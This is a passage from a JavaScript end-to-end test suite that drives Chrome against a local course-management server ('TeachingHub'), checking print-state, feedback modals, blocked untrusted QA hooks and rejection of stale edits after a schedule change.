      }, null, 2) + '\n',
      'utf8'
    );

    const writePdf = (relPath, text) => {
      const full = path.join(wsDir, relPath);
      fs.writeFileSync(
        full,
        Buffer.from(
          `%PDF-1.4\n1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n` +
          `2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj\n` +
          `3 0 obj << /Type /Page /Parent 2 0 R /Contents 4 0 R >> endobj\n` +
          `4 0 obj << /Length ${text.length + 12} >> stream\nBT (${text}) Tj ET\nendstream endobj\n%%EOF\n`,
          'ascii'
        )
      );
    };
    const quizPdfRel = `courses/Calculus_I/quizzes/${quizDate}_U1_Limits_Quiz_Student.pdf`;
    writePdf('courses/Calculus_I/worksheets/CALC1-L01_Limits_Student.pdf', 'Limits Student Handout');
    writePdf(quizPdfRel, 'Unit 1 Limits Quiz Student');
    writePdf('courses/Physics_I/notes/PHYS1-L01_Kinematics_Student.pdf', 'Kinematics Student');

    const oldSha = '1'.repeat(64);
    const derivedLessonId = `CALC1@${quizDate}@P1`;
    // Seed prior-slot print record (legacy suffix-less) + prior-slot feedback (old sha) for eae592c isolation verification.
    fs.writeFileSync(
      path.join(wsDir, '.teachinghub', 'print_state.json'),
      JSON.stringify({
        schema_version: 'teachinghub-print-state-1',
        items: {
          [`lesson:CALC1:${derivedLessonId}`]: { printed: true, ready: true, updated_at: '2026-12-18T00:00:00Z' }
        }
      }, null, 2) + '\n',
      'utf8'
    );
    fs.writeFileSync(
      path.join(wsDir, '.teachinghub', 'feedback.json'),
      JSON.stringify({
        schema_version: 'teachinghub-feedback-1',
        entries: [
          {
            id: 'fb-prior-oldsha',
            scope: 'lesson',
            course_id: 'CALC1',
            lesson_id: derivedLessonId,
            status: 'open',
            misconception: 'Prior slot misconception before reschedule',
            material_action: '',
            note: 'Should stay isolated in read-only history',
            lesson_content_sha256: oldSha,
            created_at: '2026-12-18T00:00:00Z',
            updated_at: '2026-12-18T00:00:00Z'
          }
        ]
      }, null, 2) + '\n',
      'utf8'
    );

    fs.writeFileSync(
      path.join(wsDir, 'teachinghub.json'),
      JSON.stringify({
        schema_version: 'teachinghub-config-1',
        workspace_name: 'Step 3 Ops & Modals Workspace',
        locale: 'zh-CN',
        server: { host: '127.0.0.1', port: 0 },
        courses: [
          {
            id: 'CALC1',
            name: 'Calculus I',
            short: 'Calc I',
            color: '#2C5D82',
            root: 'courses/Calculus_I',
            schedule: { format: 'csv', path: 'schedules/calc1.csv' },
            topics: { '1.1': 'Limits' }
          },
          {
            id: 'PHYS1',
            name: 'Physics I',
            short: 'Phys I',
            color: '#2E6F56',
            root: 'courses/Physics_I',
            schedule: { format: 'json', path: 'schedules/phys1.json' },
            topics: { '1.1': 'Kinematics' }
          }
        ],
        qa: { hooks: ['scripts/untrusted_workspace_hook.sh'] },
        projection: {
          enabled: true,
          static_only: true,
          allow_sandboxed_active_decks: false,
          decks_glob: 'courses/**/projection/**/BUILD.json',
          student_grants_file: '.teachinghub/student_projection_grants.json'
        }
      }, null, 2) + '\n',
      'utf8'
    );

    const hub = await startTeachingHub(['serve', '--workspace', wsDir, '--port', '0']);
    register(() => hub.stop());
    const chrome = await launchChrome();
    register(() => chrome.stop());
    const pageErrors = [];
    chrome.client.on('Runtime.exceptionThrown', (p) => pageErrors.push(JSON.stringify(p)));
    chrome.client.on('Log.entryAdded', (p) => {
      if (p.entry && p.entry.level === 'error') pageErrors.push(JSON.stringify(p.entry));
    });

    const baseUrl = `http://127.0.0.1:${hub.hubPort}`;
    const waitUntil = async (expr, timeoutMs = 6000) => {
      const deadline = Date.now() + timeoutMs;
      let last;
      while (Date.now() < deadline) {
        try {
          last = await chrome.client.evaluate(expr);
          if (last) return last;
        } catch (_) {}
        await sleep(100);
      }
      throw new Error(`Timed out waiting for condition: ${expr} (last=${JSON.stringify(last)})`);
    };

    // 1. Native Ops & QA view on "/?view=ops": prior-slot record NOT inherited; blocked hook warning shown.
    await navigateAndWait(chrome.client, `${baseUrl}/?view=ops`);
    const opsInit = await waitUntil(`(() => {
      const card = document.querySelector('.opcard[data-lesson-id="${derivedLessonId}"]');
      const qa = document.querySelector('.qa-report');
      if (!card || !qa) return null;
      return {
        cardText: card.textContent || '',
        printKey: card.dataset.printKey || '',
        hasPriorNote: Boolean(card.querySelector('.ops-prior-note')),
        hasMarkPrinted: Boolean(card.querySelector('[data-op-print]')),
        qaText: qa.textContent || ''
      };
    })()`);
    assert.ok(opsInit.printKey.includes('#'), `Expected fingerprint key, got ${opsInit.printKey}`);
    assert.equal(opsInit.hasPriorNote, true, 'Prior suffix-less print record should be surfaced as non-inherited note');
    assert.equal(opsInit.hasMarkPrinted, true, 'Quiz must still be unprinted despite legacy suffix-less record');
    assert.ok(opsInit.qaText.includes('untrusted_workspace_hook.sh'));

    // Click Run Offline QA button -> completes cleanly.
    await chrome.client.evaluate(`document.querySelector('[data-qa-run]')?.click()`);
    const qaAfterRun = await waitUntil(`(() => {
      const qa = document.querySelector('.qa-report');
      return (qa && qa.dataset.qaState && qa.dataset.qaState !== 'running') ? qa.dataset.qaState : null;
    })()`);
    assert.ok(['pass', 'warn'].includes(qaAfterRun));

    // 2. Print state lifecycle + #feedbackaction reset confirmation modal.
    await chrome.client.evaluate(`document.querySelector('.opcard[data-lesson-id="${derivedLessonId}"] [data-op-print]')?.click()`);
    await waitUntil(`Boolean(document.querySelector('.opcard[data-lesson-id="${derivedLessonId}"].done [data-op-reset]'))`);

    // Click Reset -> #feedbackaction opens; cancel keeps printed; confirm resets to unprinted!
    await chrome.client.evaluate(`document.querySelector('.opcard[data-lesson-id="${derivedLessonId}"] [data-op-reset]')?.click()`);
    const resetDlg = await waitUntil(`(() => {
      const el = document.getElementById('feedbackaction');
      return (el && el.classList.contains('show')) ? (document.getElementById('feedbackactiontitle')?.textContent || '') : null;
    })()`);
    assert.ok(resetDlg.includes('重置'));
    await chrome.client.evaluate(`document.getElementById('feedbackactioncancel')?.click()`);
    await waitUntil(`!document.getElementById('feedbackaction')?.classList.contains('show')`);
    const stillPrinted = await chrome.client.evaluate(`Boolean(document.querySelector('.opcard[data-lesson-id="${derivedLessonId}"].done [data-op-reset]'))`);
    assert.equal(stillPrinted, true, 'Cancelling reset confirmation must preserve printed state');

    await chrome.client.evaluate(`document.querySelector('.opcard[data-lesson-id="${derivedLessonId}"] [data-op-reset]')?.click()`);
    await waitUntil(`document.getElementById('feedbackaction')?.classList.contains('show')`);
    await chrome.client.evaluate(`document.getElementById('feedbackactionconfirm')?.click()`);
    await waitUntil(`Boolean(document.querySelector('.opcard[data-lesson-id="${derivedLessonId}"] [data-op-print]'))`);

    // 3. Safe File Inspector (#file-inspector): default OFF local file actions.
    await chrome.client.evaluate(`document.querySelector('.opcard[data-lesson-id="${derivedLessonId}"] .opact button.soft')?.click()`);
    const fiState = await waitUntil(`(() => {
      const box = document.getElementById('file-inspector');
      if (!box || !box.classList.contains('show')) return null;
      return {
        previewHref: document.getElementById('fi-preview-link')?.getAttribute('href') || '',
        hasCopy: Boolean(document.getElementById('fi-copy-path')),
        hasLocalOpen: Boolean(document.getElementById('fi-local-open')),
        hasLocalReveal: Boolean(document.getElementById('fi-local-reveal'))
      };
    })()`);
    assert.ok(fiState.previewHref.includes('/api/file?rel='));
    assert.equal(fiState.hasCopy, true);
    assert.equal(fiState.hasLocalOpen, false, 'Local open button MUST NOT appear when allow_local_file_actions is false');
    assert.equal(fiState.hasLocalReveal, false, 'Local reveal button MUST NOT appear when allow_local_file_actions is false');
    await chrome.client.evaluate(`document.getElementById('fi-close-btn')?.click()`);
    await waitUntil(`!document.getElementById('file-inspector')?.classList.contains('show')`);

    // Verify backend /api/open refuses 403 by default.
    const openBlockedRes = await fetch(`${baseUrl}/api/open`, {
      method: 'POST',
      headers: { Origin: baseUrl, 'Sec-Fetch-Site': 'same-origin', 'Content-Type': 'application/json' },
      body: JSON.stringify({ rel: quizPdfRel })
    });
    assert.equal(openBlockedRes.status, 403);

    // 4. Lesson Feedback Modal (#fbmodal): read-only history, handout grant, unsaved draft guard, save, evidence modal, and STALE_SLOT_CONTENT_DRIFT!
    await chrome.client.evaluate(`(() => {
      const btns = Array.from(document.querySelectorAll('.opcard[data-lesson-id="${derivedLessonId}"] .opact button'));
      btns[btns.length - 1]?.click();
    })()`);
    const fbOpenState = await waitUntil(`(() => {
      const m = document.getElementById('fbmodal');
      const hist = document.getElementById('modal-history-records');
      const grantReady = document.querySelector('#lesson-grant-box .grant-head');
      if (!m || !m.classList.contains('show') || !hist || !grantReady) return null;
      return {
        histHidden: hist.hidden,
        histSummary: document.getElementById('modal-history-summary')?.textContent || '',
        histText: document.getElementById('modal-history-body')?.textContent || '',
        curEmpty: (document.getElementById('fbcurrent')?.textContent || '').includes('暂无记录'),
        readyChecked: Boolean(document.getElementById('fb-chk-ready')?.checked),
        printedChecked: Boolean(document.getElementById('fb-chk-printed')?.checked),
        hasGrantBtn: Boolean(document.getElementById('btn-grant-handout'))
      };
    })()`);
    assert.equal(fbOpenState.histHidden, false, 'Prior slot history fold must be visible');
    assert.ok(fbOpenState.histText.includes('Prior slot misconception before reschedule'));
    assert.equal(fbOpenState.curEmpty, true, 'Current lesson feedback must start clean');
    assert.equal(fbOpenState.printedChecked, false);
    assert.equal(fbOpenState.hasGrantBtn, true, 'Student handout grant button should load inside #fbmodal');

    // Authorize student handout right inside #fbmodal -> revoke it cleanly.
    await chrome.client.evaluate(`document.getElementById('btn-grant-handout')?.click()`);
    await waitUntil(`Boolean(document.getElementById('btn-revoke-handout'))`);
    await chrome.client.evaluate(`document.getElementById('btn-revoke-handout')?.click()`);
    await waitUntil(`!document.getElementById('btn-revoke-handout') && Boolean(document.getElementById('btn-grant-handout'))`);

    // Unsaved draft guard: type text, click Cancel -> #feedbackaction opens -> Keep Editing preserves draft!
    await chrome.client.evaluate(`(() => {
      document.getElementById('fbactual').value = 'Students needed extra practice on one-sided limits';
      document.getElementById('fbcancel')?.click();
    })()`);
    await waitUntil(`document.getElementById('feedbackaction')?.classList.contains('show')`);
    await chrome.client.evaluate(`document.getElementById('feedbackactioncancel')?.click()`);
    await waitUntil(`!document.getElementById('feedbackaction')?.classList.contains('show')`);
    const keptDraft = await chrome.client.evaluate(`document.getElementById('fbactual')?.value || ''`);
    assert.equal(keptDraft, 'Students needed extra practice on one-sided limits');

    // Save lesson feedback -> appears in #fbcurrent -> mark Addressed via #feedbackaction evidence modal!
    await chrome.client.evaluate(`document.getElementById('fbsave')?.click()`);
    await waitUntil(`(document.getElementById('fbcurrent')?.textContent || '').includes('Students needed extra practice on one-sided limits')`);
    await chrome.client.evaluate(`document.querySelector('#fbcurrent .fb-entry-acts button.soft')?.click()`);
    await waitUntil(`document.getElementById('feedbackaction')?.classList.contains('show') && !document.getElementById('feedbackactionfield')?.hidden`);
    await chrome.client.evaluate(`(() => {
      document.getElementById('feedbackactionvalue').value = ${JSON.stringify(quizPdfRel)};
      document.getElementById('feedbackactionconfirm')?.click();
    })()`);
    const addressedState = await waitUntil(`(() => {
      const entry = document.querySelector('#fbcurrent .fb-entry');
      return (entry && entry.dataset.fbStatus === 'addressed') ? (entry.textContent || '') : null;
    })()`);
    assert.ok(addressedState.includes(quizPdfRel));

    // 5. Reschedule drift behind stale open modal: editing schedule + server rebuild -> stale write returns 409 STALE_SLOT_CONTENT_DRIFT & keeps draft!
    writeSchedule('Unit 1 Continuity Retake Quiz');
    const rbDriftRes = await fetch(`${baseUrl}/api/rebuild`, {
      method: 'POST',
      headers: { Origin: baseUrl, 'Sec-Fetch-Site': 'same-origin', 'Content-Type': 'application/json' },
      body: '{}'
    });
    assert.equal(rbDriftRes.status, 200);
    await chrome.client.evaluate(`(() => {
      document.getElementById('fbactual').value = 'Stale tab draft after reschedule';
      document.getElementById('fbsave')?.click();
    })()`);
    const driftToast = await waitUntil(`(() => {
      const t = document.getElementById('toast')?.textContent || '';
      return t.includes('指纹不匹配') ? t : null;
    })()`);
    assert.ok(driftToast.includes('重建索引'));
    const draftSurvivedDrift = await chrome.client.evaluate(`document.getElementById('fbactual')?.value || ''`);
    assert.equal(draftSurvivedDrift, 'Stale tab draft after reschedule', 'Failed drifted save must NOT wipe draft');

    // Close modal cleanly (confirm discard), reload "/", open rescheduled quiz -> starts clean with prior entries in read-only history!
    await chrome.client.evaluate(`document.getElementById('fbcancel')?.click()`);
    await waitUntil(`document.getElementById('feedbackaction')?.classList.contains('show')`);
    await chrome.client.evaluate(`document.getElementById('feedbackactionconfirm')?.click()`);
    await waitUntil(`!document.getElementById('fbmodal')?.classList.contains('show')`);

    await navigateAndWait(chrome.client, `${baseUrl}/?view=ops`);
    await waitUntil(`(document.querySelector('.opcard[data-lesson-id="${derivedLessonId}"]')?.textContent || '').includes('Unit 1 Continuity Retake Quiz')`);
    await chrome.client.evaluate(`(() => {
      const btns = Array.from(document.querySelectorAll('.opcard[data-lesson-id="${derivedLessonId}"] .opact button'));
      btns[btns.length - 1]?.click();
    })()`);
    const postDriftModal = await waitUntil(`(() => {
      const m = document.getElementById('fbmodal');
      if (!m || !m.classList.contains('show')) return null;
      return {
        curText: document.getElementById('fbcurrent')?.textContent || '',
        histText: document.getElementById('modal-history-body')?.textContent || ''
      };
    })()`);
    assert.ok(postDriftModal.curText.includes('暂无记录'), 'Rescheduled slot_derived lesson must not inherit prior feedback');
    assert.ok(postDriftModal.histText.includes('Students needed extra practice on one-sided limits'));
    await chrome.client.evaluate(`document.getElementById('fbcancel')?.click()`);
    await waitUntil(`!document.getElementById('fbmodal')?.classList.contains('show')`);

    // 6. Course General Feedback Modal (#gfmodal) via topbar popover + EN toggle!
    await chrome.client.evaluate(`(() => {
      document.getElementById('gf-menu-trigger')?.click();
    })()`);
    await waitUntil(`Boolean(document.querySelector('.popover [data-gf-course="CALC1"]'))`);
    await chrome.client.evaluate(`document.querySelector('.popover [data-gf-course="CALC1"]')?.click()`);
    await waitUntil(`document.getElementById('gfmodal')?.classList.contains('show')`);
    await chrome.client.evaluate(`(() => {
      document.getElementById('gfcategory').value = 'assessment';
      document.getElementById('gfpriority').value = 'high';
      document.getElementById('gftopic').value = 'Consistent rounding rule';
      document.getElementById('gfnote').value = 'Keep 3 decimal places in all quiz rubrics';
      document.getElementById('gfsave')?.click();
    })()`);
    await waitUntil(`!document.getElementById('gfmodal')?.classList.contains('show')`);
    const gfBadge = await waitUntil(`document.querySelector('#gf-menu-trigger .nav-cnt')?.textContent || ''`);
    assert.equal(gfBadge, '1');

    // Reopen #gfmodal -> mark course feedback Addressed via #feedbackaction evidence modal -> badge clears!
    await chrome.client.evaluate(`document.getElementById('gf-menu-trigger')?.click()`);
    await waitUntil(`Boolean(document.querySelector('.popover [data-gf-course="CALC1"]'))`);
    await chrome.client.evaluate(`document.querySelector('.popover [data-gf-course="CALC1"]')?.click()`);
    await waitUntil(`document.getElementById('gfmodal')?.classList.contains('show') && Boolean(document.querySelector('#gfexisting .gfitem button.soft'))`);
    await chrome.client.evaluate(`document.querySelector('#gfexisting .gfitem button.soft')?.click()`);
    await waitUntil(`document.getElementById('feedbackaction')?.classList.contains('show') && !document.getElementById('feedbackactionfield')?.hidden`);
    await chrome.client.evaluate(`(() => {
      document.getElementById('feedbackactionvalue').value = 'rubric-v2-rounding-updated';
      document.getElementById('feedbackactionconfirm')?.click();
    })()`);
    const gfResolved = await waitUntil(`(() => {
      const box = document.getElementById('gfexisting');
      if (!box) return null;
      const txt = box.textContent || '';
      return txt.includes('rubric-v2-rounding-updated') ? txt : null;
    })()`);
    assert.ok(gfResolved.includes('rubric-v2-rounding-updated'));
    await chrome.client.evaluate(`document.getElementById('gfcancel')?.click()`);
    await waitUntil(`!document.getElementById('gfmodal')?.classList.contains('show')`);
    const gfBadgeCleared = await chrome.client.evaluate(`document.querySelector('#gf-menu-trigger .nav-cnt') === null`);
    assert.equal(gfBadgeCleared, true, 'Resolving the only open course feedback must clear topbar badge');

    // Switch to EN on Ops & QA view -> verify clean English rendering with 0 console errors.
    await chrome.client.evaluate(`document.getElementById('lang-toggle')?.click()`);
    const enOps = await waitUntil(`(() => {
      const btn = document.querySelector('[data-qa-run]')?.textContent || '';
      return btn.includes('Run Offline QA') ? btn : null;
    })()`);
    assert.ok(enOps.includes('Run Offline QA'));

    const unexpectedErrors = pageErrors.filter((raw) => {
      try {
        const parsed = JSON.parse(raw);
        return !(
          parsed &&
          parsed.source === 'network' &&
          typeof parsed.text === 'string' &&
          parsed.text.includes('409') &&
          typeof parsed.url === 'string' &&
          parsed.url.endsWith('/api/feedback')
        );
      } catch (_) {
        return true;
      }
    });
    assert.equal(pageErrors.length - unexpectedErrors.length, 1, 'Expected exactly 1 intentional 409 Conflict network log from STALE_SLOT_CONTENT_DRIFT test');
    assert.deepEqual(unexpectedErrors, [], `Expected 0 unexpected console/page errors in Step 3 UI E2E, got: ${unexpectedErrors.join('; ')}`);
  });
});

test('Real Chrome E2E (Step 3 R2): same-page rebuild locks drifted modal without silent rebind (P1-1) & stale modal cannot mutate prior feedback status/evidence (P1-2)', async () => {
  await withCleanup(async (register) => {
    const wsDir = fs.mkdtempSync(path.join(os.tmpdir(), 'teachinghub-step3-r2-e2e-'));
    register(() => fs.rmSync(wsDir, { recursive: true, force: true }));

    const now = new Date();
    const pad2 = (n) => String(n).padStart(2, '0');
    const localTodayIso = `${now.getFullYear()}-${pad2(now.getMonth() + 1)}-${pad2(now.getDate())}`;
    const addCivilDays = (iso, delta) => {
      const d = new Date(`${iso}T12:00:00Z`);
      d.setUTCDate(d.getUTCDate() + delta);
      return d.toISOString().slice(0, 10);
    };
    const slotDate = addCivilDays(localTodayIso, 2);
    const derivedLessonId = `CALC1@${slotDate}@P1`;

    fs.mkdirSync(path.join(wsDir, 'schedules'), { recursive: true });
    fs.mkdirSync(path.join(wsDir, 'courses', 'Calculus_I', 'quizzes'), { recursive: true });
    fs.mkdirSync(path.join(wsDir, 'courses', 'Calculus_I', 'worksheets'), { recursive: true });
    fs.mkdirSync(path.join(wsDir, '.teachinghub'), { recursive: true });

    const writeSchedule = (title, topic) => {
      fs.writeFileSync(
        path.join(wsDir, 'schedules', 'calc1.csv'),
        'lesson_id,date,period,start_time,end_time,title,kind,topics,notes\n' +
          `,${slotDate},P1,08:30,09:20,${title},quiz,${topic},Slot lesson\n`,
        'utf8'
      );
    };
    const writePdf = (relPath, text) => {
      fs.writeFileSync(
        path.join(wsDir, relPath),
        Buffer.from(
          `%PDF-1.4\n1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n` +
          `2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj\n` +
          `3 0 obj << /Type /Page /Parent 2 0 R /Contents 4 0 R >> endobj\n` +
          `4 0 obj << /Length ${text.length + 12} >> stream\nBT (${text}) Tj ET\nendstream endobj\n%%EOF\n`,
          'ascii'
        )
      );
    };

    writeSchedule('Limits', '1.1');
    writePdf(`courses/Calculus_I/quizzes/${slotDate}_1.1_Limits_Student.pdf`, 'Limits Quiz Student');
    writePdf('courses/Calculus_I/worksheets/1.2_Continuity_Student.pdf', 'Continuity Worksheet Student');

    fs.writeFileSync(
      path.join(wsDir, 'teachinghub.json'),
      JSON.stringify({
        schema_version: 'teachinghub-config-1',
        workspace_name: 'Step 3 R2 Drift Workspace',
        locale: 'zh-CN',
        server: { host: '127.0.0.1', port: 0 },
        courses: [
          {
            id: 'CALC1',
            name: 'Calculus I',
            short: 'Calc I',
            color: '#2C5D82',
            root: 'courses/Calculus_I',
            schedule: { format: 'csv', path: 'schedules/calc1.csv' },
            topics: { '1.1': 'Limits', '1.2': 'Continuity', '2.1': 'Derivatives' }
          }
        ],
        projection: {
          enabled: true,
          static_only: true,
          allow_sandboxed_active_decks: false,
          decks_glob: 'courses/**/projection/**/BUILD.json',
          student_grants_file: '.teachinghub/student_projection_grants.json'
        }
      }, null, 2) + '\n',
      'utf8'
    );

    const hub = await startTeachingHub(['serve', '--workspace', wsDir, '--port', '0']);
    register(() => hub.stop());
    const chrome = await launchChrome();
    register(() => chrome.stop());
    const pageErrors = [];
    chrome.client.on('Runtime.exceptionThrown', (p) => pageErrors.push(JSON.stringify(p)));
    chrome.client.on('Log.entryAdded', (p) => {
      if (p.entry && p.entry.level === 'error') pageErrors.push(JSON.stringify(p.entry));
    });

    const baseUrl = `http://127.0.0.1:${hub.hubPort}`;
    const sameOrigin = {
      Origin: baseUrl,
      'Sec-Fetch-Site': 'same-origin',
      'Content-Type': 'application/json'
    };
    const waitUntil = async (expr, timeoutMs = 6000) => {
      const deadline = Date.now() + timeoutMs;
      let last;
      while (Date.now() < deadline) {
        try {
          last = await chrome.client.evaluate(expr);
          if (last) return last;
        } catch (_) {}
        await sleep(100);
      }
      throw new Error(`Timed out waiting for condition: ${expr} (last=${JSON.stringify(last)})`);
    };

    // === P1-1a: Open Limits modal, enter draft, change slot to Continuity on disk, press Cmd+Shift+R ===
    await navigateAndWait(chrome.client, `${baseUrl}/?view=ops`);
    await waitUntil(`Boolean(document.querySelector('.opcard[data-lesson-id="${derivedLessonId}"]'))`);
    await chrome.client.evaluate(`(() => {
      const btns = Array.from(document.querySelectorAll('.opcard[data-lesson-id="${derivedLessonId}"] .opact button'));
      btns[btns.length - 1]?.click();
    })()`);
    await waitUntil(`document.getElementById('fbmodal')?.classList.contains('show') && Boolean(document.getElementById('btn-grant-handout'))`);

    await chrome.client.evaluate(`(() => {
      document.getElementById('fbactual').value = 'Limits draft must NOT write to Continuity';
    })()`);

    // Change same slot on disk from Limits -> Continuity, then trigger shortcut Cmd+Shift+R in current page.
    writeSchedule('Continuity', '1.2');
    await chrome.client.evaluate(`(() => {
      document.dispatchEvent(new KeyboardEvent('keydown', { key: 'r', metaKey: true, shiftKey: true, bubbles: true, cancelable: true }));
    })()`);

    const lockedState = await waitUntil(`(() => {
      const banner = document.getElementById('fb-drift-banner');
      if (!banner || banner.hidden) return null;
      return {
        sub: document.getElementById('fbsub')?.textContent || '',
        bannerText: banner.textContent || '',
        draftValue: document.getElementById('fbactual')?.value || '',
        draftReadOnly: Boolean(document.getElementById('fbactual')?.readOnly),
        saveDisabled: Boolean(document.getElementById('fbsave')?.disabled),
        readyDisabled: Boolean(document.getElementById('fb-chk-ready')?.disabled),
        printedDisabled: Boolean(document.getElementById('fb-chk-printed')?.disabled),
        hasGrantBtn: Boolean(document.getElementById('btn-grant-handout')),
        hasRevokeBtn: Boolean(document.getElementById('btn-revoke-handout')),
        hasCopyDraftBtn: Boolean(document.getElementById('fb-copy-draft-btn'))
      };
    })()`);
    assert.ok(lockedState.sub.includes('Limits'), 'Stale modal title must stay on Limits');
    assert.ok(lockedState.bannerText.includes('Continuity'), 'Drift banner must explain new slot Continuity');
    assert.equal(lockedState.draftValue, 'Limits draft must NOT write to Continuity', 'Draft text must remain retrievable');
    assert.equal(lockedState.draftReadOnly, true);
    assert.equal(lockedState.saveDisabled, true, 'Save must be disabled on drifted modal');
    assert.equal(lockedState.readyDisabled, true, 'Ready toggle must be disabled on drifted modal');
    assert.equal(lockedState.printedDisabled, true, 'Printed toggle must be disabled on drifted modal');
    assert.equal(lockedState.hasGrantBtn, false, 'Handout grant button must be removed on drifted modal');
    assert.equal(lockedState.hasRevokeBtn, false);
    assert.equal(lockedState.hasCopyDraftBtn, true);

    // Programmatic save & print calls from drifted modal must fail closed with zero writes to Continuity.
    const blockedCalls = await chrome.client.evaluate(`(async () => {
      const sOk = await saveFeedback();
      const pOk = await setLessonPrintState('CALC1', ${JSON.stringify(derivedLessonId)}, { printed: true }, { fromModal: true });
      return { sOk, pOk };
    })()`);
    assert.equal(blockedCalls.sOk, false);
    assert.equal(blockedCalls.pOk, false);
    const opsAfterBlocked = await (await fetch(`${baseUrl}/api/operations`)).json();
    assert.equal(opsAfterBlocked.operations.feedback.length, 0, 'Drifted modal must write 0 feedback entries');
    assert.deepEqual(opsAfterBlocked.operations.print_state, {}, 'Drifted modal must write 0 print records');

    // Explicit discard closes drifted modal; reopening Continuity shows Continuity title, materials & saves to Continuity!
    await chrome.client.evaluate(`document.getElementById('fbcancel')?.click()`);
    await waitUntil(`document.getElementById('feedbackaction')?.classList.contains('show')`);
    await chrome.client.evaluate(`document.getElementById('feedbackactionconfirm')?.click()`);
    await waitUntil(`!document.getElementById('fbmodal')?.classList.contains('show')`);

    await chrome.client.evaluate(`(() => {
      const btns = Array.from(document.querySelectorAll('.opcard[data-lesson-id="${derivedLessonId}"] .opact button'));
      btns[btns.length - 1]?.click();
    })()`);
    const contModal = await waitUntil(`(() => {
      const m = document.getElementById('fbmodal');
      if (!m || !m.classList.contains('show')) return null;
      return {
        sub: document.getElementById('fbsub')?.textContent || '',
        mats: document.getElementById('fb-materials')?.textContent || '',
        saveDisabled: Boolean(document.getElementById('fbsave')?.disabled),
        bannerHidden: Boolean(document.getElementById('fb-drift-banner')?.hidden)
      };
    })()`);
    assert.ok(contModal.sub.includes('Continuity'));
    assert.ok(contModal.mats.includes('1.2_Continuity_Student.pdf'));
    assert.equal(contModal.saveDisabled, false);
    assert.equal(contModal.bannerHidden, true);

    // === P1-1b: Same-fingerprint normal rebuild keeps modal unlocked & draft saveable! ===
    await chrome.client.evaluate(`(() => {
      document.getElementById('fbactual').value = 'Continuity draft across same-fingerprint rebuild';
      document.dispatchEvent(new KeyboardEvent('keydown', { key: 'r', metaKey: true, shiftKey: true, bubbles: true, cancelable: true }));
    })()`);
    await waitUntil(`(document.getElementById('toast')?.textContent || '').includes('索引已重建完成')`);
    const sameShaState = await chrome.client.evaluate(`({
      bannerHidden: Boolean(document.getElementById('fb-drift-banner')?.hidden),
      saveDisabled: Boolean(document.getElementById('fbsave')?.disabled),
      draftValue: document.getElementById('fbactual')?.value || ''
    })`);
    assert.equal(sameShaState.bannerHidden, true, 'Same-fingerprint rebuild must NOT lock modal');
    assert.equal(sameShaState.saveDisabled, false);
    assert.equal(sameShaState.draftValue, 'Continuity draft across same-fingerprint rebuild');

    await chrome.client.evaluate(`document.getElementById('fbsave')?.click()`);
    await waitUntil(`(document.getElementById('fbcurrent')?.textContent || '').includes('Continuity draft across same-fingerprint rebuild')`);

    // Add a second Continuity entry & mark it addressed with evidence (for P1-2 reopen test), plus a course-level entry.
    await chrome.client.evaluate(`(() => {
      document.getElementById('fbactual').value = 'Continuity addressed entry';
      document.getElementById('fbsave')?.click();
    })()`);
    await waitUntil(`document.querySelectorAll('#fbcurrent .fb-entry').length === 2`);
    await chrome.client.evaluate(`document.querySelector('#fbcurrent .fb-entry button.soft')?.click()`);
    await waitUntil(`document.getElementById('feedbackaction')?.classList.contains('show') && !document.getElementById('feedbackactionfield')?.hidden`);
    await chrome.client.evaluate(`(() => {
      document.getElementById('feedbackactionvalue').value = 'orig_continuity_evidence.pdf';
      document.getElementById('feedbackactionconfirm')?.click();
    })()`);
    await waitUntil(`(document.getElementById('fbcurrent')?.textContent || '').includes('orig_continuity_evidence.pdf')`);

    const courseFbRes = await fetch(`${baseUrl}/api/feedback`, {
      method: 'POST',
      headers: sameOrigin,
      body: JSON.stringify({ course_id: 'CALC1', scope: 'course', status: 'open', note: 'Course rule still editable' })
    });
    assert.equal(courseFbRes.status, 200);
    const courseFbId = (await courseFbRes.json()).entry.id;

    // Capture the 2 Continuity entry IDs (one open, one addressed with orig_continuity_evidence.pdf).
    const opsBeforeP12 = await (await fetch(`${baseUrl}/api/operations`)).json();
    const contOpenFb = opsBeforeP12.operations.feedback.find((e) => e.scope === 'lesson' && e.status === 'open');
    const contAddrFb = opsBeforeP12.operations.feedback.find((e) => e.scope === 'lesson' && e.status === 'addressed');
    assert.ok(contOpenFb && contAddrFb);

    // === P1-2: Another window reschedules Continuity -> Derivatives and rebuilds; stale modal tries Decline, Address+Evidence, and Reopen! ===
    // Test 1 (in live open stale modal): click Decline on open entry -> 409 STALE_SLOT_CONTENT_DRIFT, modal locks, history untouched!
    writeSchedule('Derivatives', '2.1');
    const rbOtherWin = await fetch(`${baseUrl}/api/rebuild`, { method: 'POST', headers: sameOrigin, body: '{}' });
    assert.equal(rbOtherWin.status, 200);

    await chrome.client.evaluate(`(() => {
      const openCard = document.querySelector('#fbcurrent .fb-entry[data-fb-status="open"]');
      openCard?.querySelector('.fb-entry-acts button')?.click();
    })()`);
    await waitUntil(`!document.getElementById('fb-drift-banner')?.hidden`);

    // Verify stale modal is now locked; also verify stale-fingerprint Address+Evidence and Reopen against server both fail 409 and preserve status/evidence!
    const opsAfterDecline = await (await fetch(`${baseUrl}/api/operations`)).json();
    const byId1 = Object.fromEntries(opsAfterDecline.operations.feedback.map((e) => [e.id, e]));
    assert.equal(byId1[contOpenFb.id].status, 'open', 'Stale modal Decline must NOT change historical entry status');
    assert.equal(byId1[contOpenFb.id].addressed_by, undefined);
    assert.equal(byId1[contAddrFb.id].status, 'addressed');
    assert.equal(byId1[contAddrFb.id].addressed_by, 'orig_continuity_evidence.pdf');

    // Test 2 & 3: both stale-sha calls AND omitted-field calls (Decline / Address+Evidence / Reopen) must return 409 and preserve history!
    for (const staleReq of [
      {
        id: contOpenFb.id,
        course_id: 'CALC1',
        scope: 'lesson',
        lesson_id: derivedLessonId,
        status: 'addressed',
        addressed_by: 'stale_bad_evidence.pdf',
        lesson_content_sha256: contOpenFb.lesson_content_sha256,
        expected_lesson_id_source: 'slot_derived'
      },
      {
        id: contOpenFb.id,
        course_id: 'CALC1',
        scope: 'lesson',
        lesson_id: derivedLessonId,
        status: 'declined'
      },
      {
        id: contOpenFb.id,
        course_id: 'CALC1',
        scope: 'lesson',
        lesson_id: derivedLessonId,
        status: 'addressed',
        addressed_by: 'omitted_sha_bad_evidence.pdf'
      },
      {
        id: contAddrFb.id,
        course_id: 'CALC1',
        scope: 'lesson',
